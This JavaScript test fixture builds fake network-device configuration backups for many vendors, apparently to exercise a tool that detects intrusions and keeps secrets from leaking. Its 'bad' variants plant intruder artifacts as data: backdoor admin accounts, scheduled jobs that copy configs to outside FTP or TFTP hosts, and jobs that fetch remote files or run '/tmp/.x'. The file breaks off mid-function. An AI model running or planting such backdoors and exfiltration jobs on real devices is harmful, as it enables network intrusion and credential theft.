// Writes made-up tech support files and settings backups for device.js, for the demo and the tests.
// Every one takes { bad, secret }: ``bad`` adds what an intruder leaves, and ``secret`` is put wherever the real file
// keeps a password or key, so that a test can see it never comes out. Every name and address is made up; the outside
// addresses are from the ranges set aside for examples.
//
//   const M = TRAWL_MAKERS.device();
//   M.fortigate({ bad: true })      // a FortiGate settings backup, as text
//   M.sonicExp({ secret: "x" })     // a SonicWall settings export, base64 as the firewall writes it
(function (root) {
  "use strict";
  (root.TRAWL_MAKERS || (root.TRAWL_MAKERS = {})).device = function maker() {
    const S = "MADEUP-SECRET";
    const lines = (a) => a.filter((x) => x !== null && x !== false && x !== undefined).join("\n") + "\n";
    const PEM = (s) => `-----BEGIN ENCRYPTED PRIVATE KEY-----\n${s}\n${s}\n-----END ENCRYPTED PRIVATE KEY-----`;

    function fortigate({ bad = false, secret = S, version = bad ? "7.0.12" : "7.4.11" } = {}) {
      const s = secret;
      return lines([
        `#config-version=FGT60F-${version}-FW-build0523-230606:opmode=0:vdom=0:user=admin`,
        "#conf_file_ver=1234567890", "#buildno=0523", "#global_vdom=1",
        "config system global", '    set hostname "FW-EXAMPLE"', '    set timezone "GMT"', bad && "    set admin-forticloud-sso-login enable", "end",
        "config system interface",
        '    edit "wan1"', "        set ip 198.51.100.10 255.255.255.0", bad ? "        set allowaccess ping https ssh" : "        set allowaccess ping", "        set role wan", "    next",
        '    edit "internal"', "        set ip 192.168.1.1 255.255.255.0", "        set allowaccess ping https ssh", "        set role lan", "    next",
        "end",
        "config system admin",
        '    edit "admin"', '        set accprofile "super_admin"', "        set trusthost1 192.168.1.0 255.255.255.0", '        set two-factor fortitoken', `        set password ENC ${s}1`, "    next",
        bad && '    edit "Ed8x4k"', bad && '        set accprofile "super_admin"', bad && `        set password ENC ${s}2`, bad && "        config gui-dashboard", bad && "            edit 1", bad && '                set name "Status"', bad && "            next", bad && "        end", bad && "    next",
        bad && '    edit "fortigate-tech-support"', bad && '        set accprofile "super_admin"', bad && "    next",
        "end",
        "config user local", '    edit "j.example"', "        set type password", `        set passwd ENC ${s}3`, "    next", "end",
        "config user group", '    edit "vpn-users"', '        set member "j.example"', "    next", "end",
        "config firewall vip",
        '    edit "web"', "        set extip 198.51.100.11", '        set mappedip "192.168.1.20"', '        set extintf "wan1"', "        set portforward enable", "        set extport 443", "        set mappedport 443", "    next",
        bad && '    edit "desk"', bad && "        set extip 198.51.100.11", bad && '        set mappedip "192.168.1.30"', bad && "        set portforward enable", bad && "        set extport 33890", bad && "        set mappedport 3389", bad && "    next",
        "end",
        "config firewall policy",
        "    edit 1", '        set name "to the web server"', '        set srcintf "wan1"', '        set dstintf "internal"', '        set action accept', '        set srcaddr "all"', '        set dstaddr "web"', '        set service "HTTPS"', "        set logtraffic all", "    next",
        bad && "    edit 9", bad && '        set srcintf "wan1"', bad && '        set dstintf "internal"', bad && "        set action accept", bad && '        set srcaddr "all"', bad && '        set dstaddr "all"', bad && '        set service "ALL"', bad && "        set logtraffic disable", bad && "    next",
        "end",
        "config vpn ssl settings", '    set source-interface "wan1"', "    set port 10443", "end",
        "config vpn ipsec phase1-interface", '    edit "branch"', "        set remote-gw 203.0.113.20", '        set interface "wan1"', `        set psksecret ENC ${s}4`, "    next", "end",
        "config system snmp community", "    edit 1", `        set name "${s}5"`, "    next", "end",
        "config vpn certificate local", '    edit "cert"', `        set password ENC ${s}6`, `        set private-key "${PEM(s + "7")}"`, `        set certificate "-----BEGIN CERTIFICATE-----\n${s}8\n-----END CERTIFICATE-----"`, "    next", "end",
        "config wireless-controller vap", '    edit "office"', `        set passphrase ENC ${s}9`, "    next", "end",
        "config user radius", '    edit "r1"', `        set secret ENC ${s}10`, "    next", "end",
        "config system dns", "    set primary 192.0.2.53", "end",
        "config log syslogd setting", "    set status enable", bad ? '    set server "203.0.113.99"' : '    set server "192.168.1.9"', "end",
        bad && "config log eventfilter", bad && "    set system disable", bad && "end",
        !bad && "config system automation-action", !bad && '    edit "nightly"', !bad && "        set action-type cli-script", !bad && `        set script "execute backup config tftp nightly.conf 192.168.1.9"`, !bad && "    next", !bad && "end",
        bad && "config system automation-action", bad && '    edit "sync"', bad && "        set action-type cli-script", bad && `        set script "config system admin\n edit helper\n set password ${s}11\n set accprofile super_admin\n end"`, bad && "    next", bad && "end",
      ]);
    }

    function tacReport({ bad = false, secret = S } = {}) {
      return lines([
        "FW-EXAMPLE # get system status",
        `Version: FortiGate-60F v${bad ? "7.0.1" : "7.4.11"},build0157,230606 (GA.M)`,
        "Serial-Number: FGT60FTK00000001", "Hostname: FW-EXAMPLE",
        "FW-EXAMPLE # get system performance status", "Uptime: 12 days,  3 hours,  4 minutes",
        "FW-EXAMPLE # diagnose debug crashlog read",
        "1: 2026-03-01 04:05:06 <00123> application sslvpnd",
        "2: 2026-03-01 04:05:06 <00123> *** signal 11 (Segmentation fault) received ***",
        bad && 'date=2026-03-01 time=04:10:00 logid="0100032001" type="event" user="Local_Process_Access" msg="Edit system.admin"',
        "FW-EXAMPLE # show system admin", "config system admin", '    edit "admin"', '        set accprofile "super_admin"', `        set password ENC ${secret}`, "    next", "end",
      ]);
    }

    function ciscoConfig({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "!", `! Last configuration change at 12:34:56 UTC Tue Oct 17 2023 by ${bad ? "cisco_tac_admin" : "admin"}`,
        "! NVRAM config last updated at 09:00:00 UTC Mon Oct 16 2023 by admin", "!", "version 17.9", "service timestamps log datetime msec", "service password-encryption", "!",
        "hostname RTR-EXAMPLE", "!", `enable secret 9 $9$${s}1`, `enable password 7 ${s}2`, "!",
        `username admin privilege 15 secret 9 $9$${s}3`,
        bad && `username cisco_support privilege 15 password 7 ${s}4`,
        "!", bad ? "ip http server" : "no ip http server", "ip http secure-server", !bad && "ip http access-class 10",
        "ip name-server 192.0.2.53", "logging host 192.168.1.9", bad && "no logging on",
        `snmp-server community ${s}5 RO`, `snmp-server host 192.168.1.9 version 2c ${s}6`, `snmp-server user u g v3 auth sha ${s}7 priv aes 128 ${s}8`,
        `tacacs server T1`, ` address ipv4 192.168.1.8`, ` key 7 ${s}9`,
        `crypto isakmp key ${s}10 address 203.0.113.5`, `ntp authentication-key 1 md5 ${s}11 7`,
        "crypto pki certificate chain TP-self-signed-1", " certificate self-signed 01", `  3082022B 30820194 A0030201 02020101 ${s}`, "  30101309 2A864886 F70D0101 05050030", "  \tquit",
        "interface GigabitEthernet0/0", " ip address 198.51.100.2 255.255.255.0", ` standby 1 authentication md5 key-string ${s}12`, "!",
        "interface Tunnel0", " tunnel destination 203.0.113.44", "!",
        bad && "ip nat inside source static tcp 192.168.1.30 3389 198.51.100.2 3389",
        bad && "event manager applet backup", bad && " event timer cron cron-entry \"0 2 * * *\"", bad && ` action 1.0 cli command "copy running-config ftp://u:${s}13@203.0.113.77/c"`,
        !bad && "event manager applet nightly", !bad && ` action 1.0 cli command "copy running-config ftp://u:${s}13@192.168.1.9/c"`,
        "!", "line vty 0 4", ` password 7 ${s}14`, " transport input ssh", "!", "end",
      ]);
    }

    function asaConfig({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        ": Saved", ":", ": Written by enable_15 at 12:34:56.789 UTC Tue Oct 17 2023", "!", "ASA Version 9.16(4)", "!", "hostname ASA-EXAMPLE",
        `enable password $sha512$5000$${s}1 pbkdf2`, `passwd ${s}2 encrypted`,
        "interface GigabitEthernet0/0", " nameif outside", " security-level 0", " ip address 198.51.100.3 255.255.255.0",
        `username admin password ${s}3 pbkdf2 privilege 15`,
        "access-list OUT extended permit tcp any host 192.168.1.20 eq https",
        bad && "access-list OUT extended permit ip any any", bad && "access-list OUT extended permit tcp any host 192.168.1.30 eq 3389",
        "access-group OUT in interface outside", "logging enable",
        bad ? "ssh 0.0.0.0 0.0.0.0 outside" : "ssh 192.168.1.0 255.255.255.0 inside",
        "webvpn", " enable outside",
        "tunnel-group vpn1 type remote-access", `tunnel-group 203.0.113.5 ipsec-attributes`, ` ikev1 pre-shared-key ${s}4`,
        `failover key ${s}5`, `aaa-server LDAP (inside) host 192.168.1.8`, ` ldap-login-password ${s}6`, ` key ${s}7`,
      ]);
    }

    function showTech({ bad = false, secret = S } = {}) {
      const bar = (c) => `------------------ ${c} ------------------`;
      return lines([
        bar("show version"), "", `Cisco IOS XE Software, Version ${bad ? "17.09.03" : "17.09.04a"}`, "Cisco IOS Software [Cupertino], ISR Software",
        "RTR-EXAMPLE uptime is 5 weeks, 2 days, 1 hour", "cisco ISR4331/K9 (1RU) processor with 1000K/6147K bytes of memory.", "Processor board ID FDO12345678",
        "", bar("show clock"), "", "*12:00:00.000 UTC Wed Oct 18 2023", "",
        bar("show running-config"), "", ciscoConfig({ bad, secret }), "",
        bar("show logging"), "",
        "Log Buffer (4096 bytes):",
        "Oct 17 11:00:00.000: %SYS-5-CONFIG_I: Configured from console by admin on vty0 (192.168.1.5)",
        bad && "Oct 17 11:05:00.000: %SEC_LOGIN-5-WEBLOGIN_SUCCESS: Login Success [user: cisco_tac_admin] [Source: 203.0.113.5] at 11:05:00 UTC Tue Oct 17 2023",
        bad && "Oct 17 11:06:00.000: %SYS-5-CONFIG_P: Configured programmatically by process SEP_webui_wsma_http from console as cisco_support on line",
        bad && "Oct 17 11:07:00.000: %WEBUI-6-INSTALL_OPERATION_INFO: User: cisco_tac_admin, Install Operation: ADD cisco_service.conf",
        "", bar("show flash: all"), bad && "  12  4096 Oct 17 2023 firmware_update.log",
      ]);
    }

    const b64 = (s) => btoa(s);
    function sonicExp({ bad = false, secret = S } = {}) {
      const p = [["buildNum", bad ? "7.0.1-5018" : "7.1.2-7019"], ["shortProdName", "TZ 370"], ["serialNumber", "0017C5000001"], ["firewallName", "SW-EXAMPLE"],
        ["userObjId_0", "j.example"], ["userObjPasswd_0", secret + "1"], ["userObjTimeCreated_0", "1700000000"], ["userObjTotpKey_0", secret + "2"],
        ["userObjOtpSecretThing_0", secret + "3"], ["radiusSharedKey", secret + "4"], ["someOddName", secret + "5"], ["ipsecPskVal_0", secret + "6"], ["snmp_getCommunityName", secret + "7"],
        ["policyAction_0", "2"], ["policySrcZone_0", "WAN"], ["policyDstZone_0", "LAN"], ["policyDstSvc_0", bad ? "" : "HTTPS"], ["policySrcNet_0", ""], ["policyDstNet_0", bad ? "" : "web server"], ["policyEnabled_0", "1"],
        ["addrObjId_0", "web server"], ["addrObjIp1_0", "203.0.113.9"], ["syslogServerName_0", "192.168.1.9"], ["sslvpnSvcPort", "4433"]];
      return b64(p.map(([k, v]) => k + "=" + encodeURIComponent(v).replace(/%20/g, "+")).join("&")) + "&&";
    }
    function sonicTsr({ bad = false, secret = S } = {}) {
      return lines(["SonicWall Tech Support Report", "", "Model : TZ 370", "Serial Number : 0017C5000001", `Firmware Version : SonicOS Enhanced ${bad ? "7.0.1-5018" : "7.1.2-7019"}`, "Firewall Name : SW-EXAMPLE", "Up Time : 3 Days",
        "--Users--", "User: j.example", `Password : ${secret}1`, `Pre-shared Key: ${secret}2`]);
    }

    function sophos({ bad = false, secret = S } = {}) {
      const rule = (name, src, dst, svc) => `<FirewallRule><Name>${name}</Name><Status>Enable</Status><NetworkPolicy><Action>Accept</Action><SourceZones><Zone>WAN</Zone></SourceZones><DestinationZones><Zone>LAN</Zone></DestinationZones>${src}${dst}${svc}</NetworkPolicy></FirewallRule>`;
      return `<?xml version="1.0" encoding="UTF-8"?>\n<Configuration APIVersion="1905.1">\n` +
        `<User><Username>admin</Username><UserType>Administrator</UserType><Profile>Administrator</Profile><Password>${secret}1</Password><PasswordHash>${secret}2</PasswordHash></User>\n` +
        `<User><Username>j.example</Username><UserType>User</UserType><Group>Open Group</Group></User>\n` +
        rule("web", "", "<DestinationNetworks><Network>web</Network></DestinationNetworks>", "<Services><Service>HTTPS</Service></Services>") +
        (bad ? rule("open", "", "", "") + rule("desk", "", "<DestinationNetworks><Network>desk</Network></DestinationNetworks>", "<Services><Service>RDP</Service></Services>") : "") +
        `<SyslogServers><Name>s</Name><ServerAddress>192.168.1.9</ServerAddress></SyslogServers>` +
        `<VPNIPSecConnection><Configuration><Name>branch</Name><RemoteHost>203.0.113.20</RemoteHost><PresharedKey>${secret}3</PresharedKey></Configuration></VPNIPSecConnection></Configuration>\n`;
    }

    function watchguard({ bad = false, secret = S } = {}) {
      const pol = (name, to, svc) => `<abs-policy><name>${name}</name><firewall>1</firewall><enabled>true</enabled><service>${svc}</service><from-alias-list><alias>Any-External</alias></from-alias-list><to-alias-list><alias>${to}</alias></to-alias-list></abs-policy>`;
      return `<?xml version="1.0"?>\n<profile><for-version>12.10</for-version><system-parameters><device-conf><system-name>WG-EXAMPLE</system-name></device-conf><snmp><community-string>${secret}1</community-string></snmp></system-parameters>` +
        `<abs-policy-list>${pol("web-in", "web.snat", "HTTPS-proxy")}${pol("sslvpn", "Firebox", "WatchGuard SSLVPN")}${pol("WatchGuard Authentication", "Firebox", "WG-Auth")}${bad ? pol("rdp-in", "desk.snat", "RDP") + pol("manage", "Firebox", "WG-Fireware-XTM-WebUI") : ""}</abs-policy-list>` +
        `<ike><pre-shared-key>${secret}2</pre-shared-key></ike><auth><password>${secret}3</password><private-key>${secret}4</private-key></auth></profile>\n`;
    }

    function paloalto({ bad = false, secret = S } = {}) {
      const m = (a) => a.map((x) => `<member>${x}</member>`).join("");
      const rule = (name, app, svc, dst) => `<entry name="${name}"><from>${m(["untrust"])}</from><to>${m(["dmz"])}</to><source>${m(["any"])}</source><destination>${m([dst])}</destination><application>${m([app])}</application><service>${m([svc])}</service><action>allow</action></entry>`;
      return `<?xml version="1.0"?>\n<config version="11.1.0" urldb="paloaltonetworks" detail-version="11.1.2"><mgt-config><users><entry name="admin"><phash>${secret}1</phash><public-key>${secret}2</public-key><permissions><role-based><superuser>yes</superuser></role-based></permissions></entry></users></mgt-config>` +
        `<shared><log-settings><syslog><entry name="s"><server><entry name="a"><server>192.168.1.9</server></entry></server></entry></syslog></log-settings></shared>` +
        `<devices><entry name="localhost.localdomain"><deviceconfig><system><hostname>PA-EXAMPLE</hostname><permitted-ip><entry name="192.168.1.0/24"/></permitted-ip><snmp-setting><access-setting><version><v2c><snmp-community-string>${secret}3</snmp-community-string></v2c></version></access-setting></snmp-setting></system></deviceconfig>` +
        `<network><ike><gateway><entry name="g"><authentication><pre-shared-key><key>${secret}4</key></pre-shared-key></authentication></entry></gateway></ike></network>` +
        `<vsys><entry name="vsys1"><rulebase><security><rules>${rule("web", "web-browsing", "application-default", "web")}${bad ? rule("all", "any", "any", "any") : ""}</rules></security></rulebase></entry></vsys></entry></devices></config>\n`;
    }
    function panLog({ bad = false } = {}) {
      return lines([
        '2026-03-12 10:00:00.000 -0000 {"level":"info","msg":"gpsvc started"}',
        bad && "2026-03-12 10:00:05 failed to unmarshal session(../../../example) from 203.0.113.5",
        "2026-03-12 10:00:09 session closed",
      ]);
    }
    function panSystem({ version = "10.2.9" } = {}) {
      return lines(["hostname: PA-EXAMPLE", "model: PA-440", "serial: 012345678901", `sw-version: ${version}`, "uptime: 3 days, 1:02:03"]);
    }

    function pfsense({ bad = false, secret = S, brand = "pfsense" } = {}) {
      const rule = (body) => `<rule><type>pass</type><interface>wan</interface>${body}</rule>`;
      return `<?xml version="1.0"?>\n<${brand}><version>23.3</version><revision><time>1700000000</time><description>saved</description><username>admin@${bad ? "203.0.113.5" : "192.168.1.5"} (Local Database)</username></revision>` +
        `<system><hostname>PF-EXAMPLE</hostname><dnsserver>192.0.2.53</dnsserver><group><name>admins</name><member>0</member>${bad ? "<member>2000</member>" : ""}</group>` +
        `<user><name>admin</name><uid>0</uid><bcrypt-hash>${secret}1</bcrypt-hash></user>${bad ? `<user><name>helpdesk</name><uid>2000</uid><md5-hash>${secret}2</md5-hash><authorizedkeys>${secret}3</authorizedkeys></user>` : ""}</system>` +
        `<nat><rule><interface>wan</interface><source><any/></source><destination><port>443</port></destination><target>192.168.1.20</target><local-port>443</local-port></rule>` +
        (bad ? "<rule><interface>wan</interface><source><any/></source><destination><port>33890</port></destination><target>192.168.1.30</target><local-port>3389</local-port></rule>" : "") + "</nat>" +
        `<filter>${bad ? "" : rule("<source><any/></source><destination><network>wanip</network><port>1194</port></destination>")}${rule("<source><any/></source><destination><address>192.168.1.20</address><port>443</port></destination><associated-rule-id>x</associated-rule-id>")}${bad ? rule("<source><any/></source><destination><network>(self)</network><port>443</port></destination>") + rule("<source><any/></source><destination><any/></destination>") : ""}</filter>` +
        `<cron><item><command>/usr/bin/nice -n20 /etc/rc.periodic daily</command></item>${bad ? "<item><command>sh -c /tmp/.x</command></item>" : ""}</cron>` +
        `<cert><refid>1</refid><crt>${secret}4</crt><prv>${secret}5</prv></cert><ipsec><phase1><remote-gateway>203.0.113.20</remote-gateway><pre-shared-key>${secret}6</pre-shared-key></phase1></ipsec>` +
        `<openvpn><openvpn-server><local_port>1194</local_port><tls>${secret}7</tls><shared_key>${secret}8</shared_key></openvpn-server></openvpn><snmpd><rocommunity>${secret}9</rocommunity></snmpd></${brand}>\n`;
    }

    function routeros({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        `# 2026-03-12 10:00:00 by RouterOS ${bad ? "6.42" : "7.24.3"}`, "# software id = AAAA-BBBB", "# model = RB4011", "# serial number = HC000000001",
        "/system identity", "set name=MT-EXAMPLE",
        "/interface wireless security-profiles", `add name=office wpa2-pre-shared-key=${s}1 \\`, `    wpa-pre-shared-key="${s}2"`,
        "/ppp secret", `add name=j.example password=${s}3 service=l2tp`,
        "/snmp community", `add addresses=192.168.1.0/24 name=${s}4`,
        "/ip firewall filter", "add action=accept chain=input comment=vpn dst-port=1701 protocol=udp",
        bad && "add action=accept chain=input dst-port=8291 protocol=tcp",
        "/ip firewall nat", "add action=masquerade chain=srcnat out-interface-list=WAN",
        bad && "add action=dst-nat chain=dstnat dst-port=3389 in-interface-list=WAN protocol=tcp to-addresses=192.168.88.30",
        bad && "/ip socks", bad && "set enabled=yes port=4145",
        bad && "/interface l2tp-client", bad && `add connect-to=203.0.113.66 name=lvpn password=${s}5 user=x`,
        "/system scheduler", bad ? 'add interval=10m name=upd on-event="/tool fetch url=http://203.0.113.66/x mode=http"' : 'add interval=1d name=backup on-event="/system backup save name=daily"',
        bad && "/system script", bad && `add name=a source="/user add name=x password=\\"${s}6\\" group=full"`,
        "/user", "add group=full name=admin2", bad && `add group=full name=ops password=${s}7`,
        !bad && "/system scheduler", !bad && 'add interval=5m name=ddns on-event="/tool fetch url=https://ddns.example.net/update keep-result=no"',
        "/ip dns", "set servers=192.0.2.53",
      ]);
    }

    function junos({ bad = false, secret = S } = {}) {
      return lines([
        "## Last commit: 2026-03-12 10:00:00 UTC by admin", "set version 21.4R3.15", "set system host-name SRX-EXAMPLE",
        `set system root-authentication encrypted-password "$6$${secret}1"`, "set system login user admin class super-user", "set system services ssh",
        `set snmp community ${secret}2 authorization read-only`, "set system name-server 192.0.2.53", "set system syslog host 10.0.0.5 any notice",
        "set security zones security-zone trust host-inbound-traffic system-services all", "set security zones security-zone untrust host-inbound-traffic system-services ping",
        bad && "set security zones security-zone untrust host-inbound-traffic system-services https",
        "set security policies from-zone untrust to-zone dmz policy web match source-address any", "set security policies from-zone untrust to-zone dmz policy web match destination-address web-srv",
        "set security policies from-zone untrust to-zone dmz policy web match application junos-https", "set security policies from-zone untrust to-zone dmz policy web then permit",
        bad && "set security policies from-zone untrust to-zone trust policy any match source-address any", bad && "set security policies from-zone untrust to-zone trust policy any match destination-address any",
        bad && "set security policies from-zone untrust to-zone trust policy any match application any", bad && "set security policies from-zone untrust to-zone trust policy any then permit",
        "set security nat destination pool web address 10.0.0.80/32", "set security nat destination pool web address port " + (bad ? "3389" : "443"),
        "set security nat destination rule-set in rule web match destination-address 203.0.113.10/32", "set security nat destination rule-set in rule web match destination-port 443",
        "set security nat destination rule-set in rule web then destination-nat pool web",
        bad && 'set event-options policy p then execute-commands commands "file copy /config/juniper.conf.gz ftp://198.51.100.9/"',
      ]);
    }

    function edgeos({ bad = false, secret = S } = {}) {
      return lines([
        "firewall {", "    name WAN_LOCAL {", "        default-action drop", "        rule 10 {", "            action accept", "            state {", "                established enable", "            }", "        }",
        bad && "        rule 20 {", bad && "            action accept", bad && "            destination {", bad && "                port 22", bad && "            }", bad && "        }",
        "    }", "}", "interfaces {", "    ethernet eth0 {", "        address dhcp", "    }", "}",
        "service {", "    nat {", "        rule 1 {", "            type destination", "            destination {", "                port 443", "            }",
        "            inside-address {", "                address 192.168.1.20", `                port ${bad ? "3389" : "443"}`, "            }", "        }", "    }", "}",
        "system {", "    host-name ER-EXAMPLE", "    login {", "        user admin {", "            authentication {", `                encrypted-password $6$${secret}1`, "            }", "            level admin", "        }", "    }",
        "    task-scheduler {", "        task t {", "            executable {", `                path ${bad ? "/tmp/.x" : "/config/scripts/update.sh"}`, "            }", "        }", "    }", "}",
      ]);
    }

    function unifiJson({ bad = false, secret = S } = {}) {
      return JSON.stringify({
        system: { "host-name": "USG-EXAMPLE", "task-scheduler": { task: { t: { executable: { path: bad ? "/tmp/.x" : "/config/scripts/update.sh" } } } } },
        service: { nat: { rule: { 1: { type: "destination", destination: { port: "443" }, "inside-address": { address: "192.168.1.20", port: bad ? "3389" : "443" } } } } },
        interfaces: { ethernet: { eth0: { pppoe: { 0: { password: secret + "1" } } } } },
      }, null, 2) + "\n";
    }

    function gaia({ bad = false, secret = S } = {}) {
      return lines([
        "#", "# Configuration of CP-EXAMPLE", "# Language version: 15.1v1", "#", "set hostname CP-EXAMPLE", "set installer policy check-for-updates-period 3",
        `set expert-password-hash $6$${secret}1`, "set user admin shell /etc/cli.sh", `set user admin password-hash $6$${secret}2`, "add allowed-client host any-host",
        "set dns mode default", "set dns primary 192.0.2.53", `add snmp traps receiver 10.0.0.5 version v2 community ${secret}3`,
        bad && 'add cron job upd command "curl http://198.51.100.9/a -o /tmp/a" recurrence daily time 3:00',
        !bad && 'add cron job backup command "/home/admin/backup.sh" recurrence daily time 3:00',
      ]);
    }

    function zyxel({ bad = false, secret = S } = {}) {
      return lines([
        "! made-up settings", "interface ge1", " ip address 198.51.100.2 255.255.255.0", "!", `username admin encrypted-password $4$${secret}1 user-type admin`, `username alice password ${secret}2 user-type user`,
        "hostname ZY-EXAMPLE",
        `ip virtual-server WEB interface ge1 original-ip 198.51.100.3 map-to WEB_SRV map-type port protocol tcp original-port 443 mapped-port ${bad ? "3389" : "443"}`, "secure-policy activate",
      ]);
    }

    function panSet({ bad = false, secret = S } = {}) {
      return lines([
        "set deviceconfig system hostname PA-EXAMPLE", `set mgt-config users admin phash ${secret}1`, "set mgt-config users admin permissions role-based superuser yes",
        "set rulebase security rules web from untrust", "set rulebase security rules web to dmz", "set rulebase security rules web source any", "set rulebase security rules web destination web-srv",
        `set rulebase security rules web application ${bad ? "ms-rdp" : "ssl"}`, "set rulebase security rules web service application-default", "set rulebase security rules web action allow",
      ]);
    }

    // ---- switches, pfSense's Product-Info.txt and ``show version``. Every place such a file keeps a secret has one.
    function nxos({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "!Command: show running-config", "!Running configuration last done at: Thu Mar 12 10:00:00 2026", "!Time: Thu Mar 12 11:00:00 2026", "", "version 10.4(5) Bios:version 01.11", "hostname NX-EXAMPLE",
        bad && "feature telnet", "feature nxapi", bad && "nxapi http port 80",
        `username admin password 5 $5$abc$${s}1  role network-admin`, `username viewer password 5 ${s}2  role network-operator`, `username admin sshkey ssh-rsa AAAA${s}3`,
        `enable secret 5 $5$${s}4`, `snmp-server user admin network-admin auth md5 0x${s}5 priv 0x${s}6 localizedkey`,
        bad && `snmp-server community ${s}7 group network-admin`, bad && `snmp-server host 10.0.0.9 traps version 2c ${s}8`,
        `radius-server host 10.0.0.8 key 7 "${s}9"`, `tacacs-server key 7 "${s}10"`, `ntp authentication-key 1 md5 ${s}11 7`,
        "interface Ethernet1/1", "  ip address 198.51.100.2/24", `  ip ospf message-digest-key 1 md5 3 ${s}12`, "  hsrp 1", `    authentication text ${s}13`,
        "router bgp 65000", "  neighbor 203.0.113.9", `    password 3 ${s}14`, "logging server 10.0.0.5 5", "ip name-server 192.0.2.53",
        bad && "event manager applet copy-out", bad && "  event syslog pattern CONFIG", bad && '  action 1.0 cli command "copy running-config tftp://203.0.113.66/nx.cfg"',
      ]);
    }

    function aoscx({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "Current configuration:", "!", "!Version ArubaOS-CX FL.10.13.1101", "hostname CX-EXAMPLE",
        `user admin group administrators password ciphertext ${s}1`, `user viewer group operators password plaintext ${s}2`,
        `radius-server host 10.0.0.8 key ciphertext ${s}3`, `tacacs-server host 10.0.0.7 key plaintext ${s}4`,
        bad && "telnet server vrf default", "ssh server vrf mgmt", bad && `snmp-server community ${s}5`, bad && `snmp-server host 10.0.0.9 trap version v2c community ${s}6`,
        `snmpv3 user monitor auth sha auth-pass ciphertext ${s}7 priv aes priv-pass ciphertext ${s}8`,
        "logging 10.0.0.5", "interface mgmt", "    ip static 10.0.0.2/24",
      ]);
    }

    function aoss({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "Running configuration:", "", "; J9773A Configuration Editor; Created on release #YA.16.02.0012", "; Ver #0c:14.fc.f4", "", 'hostname "AS-EXAMPLE"',
        'password operator user-name "viewer" sha1', ` "${s}1"`, 'password manager user-name "admin" sha1', ` "${s}2"`,
        `encrypted-password manager user-name "admin" ${s}3=`, `password port-access user-name "dot1x" plaintext "${s}4"`,
        'aaa authentication local-user "backup" group "backup" password sha1', ` "${s}5"`,
        !bad && "no telnet-server", bad && "telnet-server", bad && "web-management plaintext",
        bad && `snmp-server community "${s}6" operator unrestricted`, bad && `snmp-server host 10.0.0.9 community "${s}7" trap-level critical`,
        `snmpv3 user "monitor" auth sha "${s}8" priv aes "${s}9"`,
        `radius-server host 10.0.0.8 encrypted-key "${s}10="`, `radius-server key "${s}11"`, `tacacs-server encrypted-key "${s}key="`,
        "key chain k", "   key 1", `      encrypted-key "${s}12="`, "logging 10.0.0.5", "vlan 1", '   name "DEFAULT_VLAN"', "   ip address 10.0.0.2 255.255.255.0", "   exit",
      ]);
    }

    function comware({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "#", " version 7.1.070, Release 6126P15", "#", " sysname CW-EXAMPLE", "#", bad && " telnet server enable", bad && " ip http enable", bad && " undo info-center enable", " info-center loghost 10.0.0.5",
        "#", ` super password role network-admin hash $h$6$${s}1`, "#",
        "local-user admin class manage", ` password hash $h$6$${s}2`, " service-type ssh terminal", " authorization-attribute user-role network-admin",
        "#", "local-user remote class network", ` password cipher $c$3$${s}3`, " service-type sslvpn", "#",
        bad && ` snmp-agent community write cipher $c$3$${s}4`, bad && ` snmp-agent community read ${s}5`,
        ` snmp-agent usm-user v3 monitor ops cipher authentication-mode sha $c$3$${s}6 privacy-mode aes128 $c$3$${s}7`,
        bad && ` snmp-agent target-host trap address udp-domain 10.0.0.9 params securityname cipher $c$3$${s}8 v2c`,
        "#", "interface Vlan-interface1", " ip address 10.0.0.2 255.255.255.0", ` vrrp vrid 1 authentication-mode simple plain ${s}9`, ` ospf authentication-mode md5 1 cipher $c$3$${s}10`,
        "#", "radius scheme r", ` key authentication cipher $c$3$${s}11`, "#", "return",
      ]);
    }

    function netgear({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "SYSTEM CONFIG FILE ::= BEGIN", "! Model: GS752TPP", "! System Description: NETGEAR 48-Port Gigabit Smart Managed Pro Switch", "! Firmware Version: 6.0.10.14 [Jul 29 2022]", "! System Name: NG-EXAMPLE",
        "!", 'system name "NG-EXAMPLE"', "ip address 10.0.0.2 mask 255.255.255.0", `username "admin" secret encrypted ${s}1`,
        `snmp user "monitor" "AUTH" auth md5 encrypted ${s}2`, `snmp community "${s}3" enable 0.0.0.0 mask 0.0.0.0 ${bad ? "rw" : "ro"}`, `snmp host 10.0.0.9 enable version 2c "${s}4"`,
      ]);
    }

    function tplink({ bad = false, secret = S } = {}) {
      const s = secret;
      return lines([
        "!T2600G-52TS", "#", "vlan 10", ' name "office"', "#", 'hostname "TP-EXAMPLE"', `user name admin privilege admin secret 5 ${s}1`, `user name viewer privilege operator password 7 ${s}2`,
        `enable password 7 ${s}3`, bad ? "telnet enable" : "telnet disable", bad && "ip http server", "ip ssh server",
        bad && `snmp-server community ${s}4 read-write viewDefault`, `snmp-server user monitor ops v3 authPriv auth sha ${s}5 priv des ${s}6`,
        `radius-server host 10.0.0.8 key ${s}7`, "logging host index 1 10.0.0.5 6", "interface vlan 1", " ip address 10.0.0.2 255.255.255.0", "#", "end",
      ]);
    }

    function pfinfo() {
      return lines(["Product Name: pfSense", "Platform: Netgate 4100", "Netgate Device ID: 0123456789abcdef", "Serial: 1234567890AB", "pfSense version: 2.7.2-RELEASE", "Built On: Wed Dec 6 2023"]);
    }

    function iosVersion() {
      return lines([
        "router#show version", "Cisco IOS XE Software, Version 17.09.04a", "Cisco IOS Software [Cupertino], Catalyst L3 Switch Software, Version 17.9.4a, RELEASE SOFTWARE (fc3)",
        "Technical Support: http://www.cisco.com/techsupport", "Copyright (c) 1986-2023 by Cisco Systems, Inc.", "", "IOS-EXAMPLE uptime is 2 weeks, 1 day", "cisco C9300-24P (X86) processor with 1K/2K bytes of memory.", "Processor board ID FCW00000001",
      ]);
    }

    function ftdVersion() {
      return lines(["-----------------[ FTD-EXAMPLE ]-----------------", "Model                     : Cisco Firepower 2110 Threat Defense (77) Version 7.0.1 (Build 84)", "UUID                      : 00000000-0000-0000-0000-000000000000"]);
    }

    function ftdConfig({ bad = false, secret = S } = {}) {
      return lines([
